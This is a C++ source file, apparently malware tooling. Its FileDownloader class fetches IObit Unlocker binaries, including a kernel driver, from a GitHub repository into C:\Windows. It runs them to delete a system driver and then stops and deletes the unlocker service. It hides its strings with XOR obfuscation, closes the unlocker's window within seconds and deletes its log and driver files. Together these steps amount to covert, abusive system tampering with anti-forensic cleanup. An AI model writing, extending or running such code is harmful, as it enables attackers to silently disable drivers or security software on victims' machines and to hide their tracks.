class FileDownloader
{
private:
    struct FileInfo
    {
        std::string url;
        std::string localPath;
    };

    std::vector<FileInfo> files = {
     {xor_a("https://github.com/xxxxiforgooor/files/raw/refs/heads/main/IObitUnlocker.dll"),
      xor_a("C:\\Windows\\IObitUnlocker.dll")},
     {xor_a("https://github.com/xxxxiforgooor/files/raw/refs/heads/main/IObitUnlocker.exe"),
      xor_a("C:\\Windows\\IObitUnlocker.exe")},
     {xor_a("https://github.com/xxxxiforgooor/files/raw/refs/heads/main/IObitUnlockerExtension.dll"),
      xor_a("C:\\Windows\\IObitUnlockerExtension.dll")},
     {xor_a("https://github.com/xxxxiforgooor/files/raw/refs/heads/main/IObitUnlocker.sys"),
      xor_a("C:\\Windows\\IObitUnlocker.sys")}
    };

    bool FileExists(const std::string& path) const
    {
        return GetFileAttributesA(path.c_str()) != INVALID_FILE_ATTRIBUTES;
    }

    bool DownloadFile(const std::string& url, const std::string& dest) const
    {
        return URLDownloadToFileA(nullptr, url.c_str(), dest.c_str(), 0, nullptr) == S_OK;
    }

    bool DownloadMissingFiles()
    {
        std::vector<std::string> failedDownloads;

        for (const auto& file : files)
        {
            if (!FileExists(file.localPath))
            {
                if (!DownloadFile(file.url, file.localPath))
                {
                    failedDownloads.push_back(file.localPath);
                }
            }
        }

        return failedDownloads.empty();
    }

    void ExecuteUnlocker() const
    {
        const std::string bok1 = xor_a("C:\\Windows\\IObitUnlocker.exe /Delete C:\\Windows\\System32\\drivers\\iobit.sys /Advanced");
        const std::string bok2 = xor_a("sc stop IObitUnlocker > NUL 2>&1");
        const std::string bok3 = xor_a("sc delete IObitUnlocker > NUL 2>&1");
        system(bok1.c_str());
        std::this_thread::sleep_for(std::chrono::milliseconds(500));
        system(bok2.c_str());
        std::this_thread::sleep_for(std::chrono::milliseconds(500));
        system(bok3.c_str());
        std::this_thread::sleep_for(std::chrono::milliseconds(500));
    }

    void CleanupFiles() const
    {
        remove(xor_a("C:\\Windows\\IObitUnlocker.log"));
        remove(xor_a("C:\\Windows\\IObitUnlocker.sys"));
    }

public:
    bool VerifyFilesExist() const
    {
        for (const auto& file : files)
        {
            if (!FileExists(file.localPath))
                return false;
        }
        return true;
    }

    bool DownloadFiles()
    {
        return DownloadMissingFiles();
    }

    void Execute()
    {
        DownloadMissingFiles();

        std::thread([]() {
            const auto deadline = std::chrono::steady_clock::now() + std::chrono::seconds(10);
            while (std::chrono::steady_clock::now() < deadline) {
                HWND unlocker_wnd = FindWindowA(nullptr, xor_a("IObit Unlocker"));
                if (unlocker_wnd) {
                    PostMessage(unlocker_wnd, WM_CLOSE, 0, 0);
                    break;
                }
                std::this_thread::sleep_for(std::chrono::milliseconds(5));
            }
            }).detach();

        std::this_thread::sleep_for(std::chrono::milliseconds(100));
        ExecuteUnlocker();
        CleanupFiles();
    }
};

void DeleteSys()
{
    FileDownloader downloader;
    downloader.Execute();
}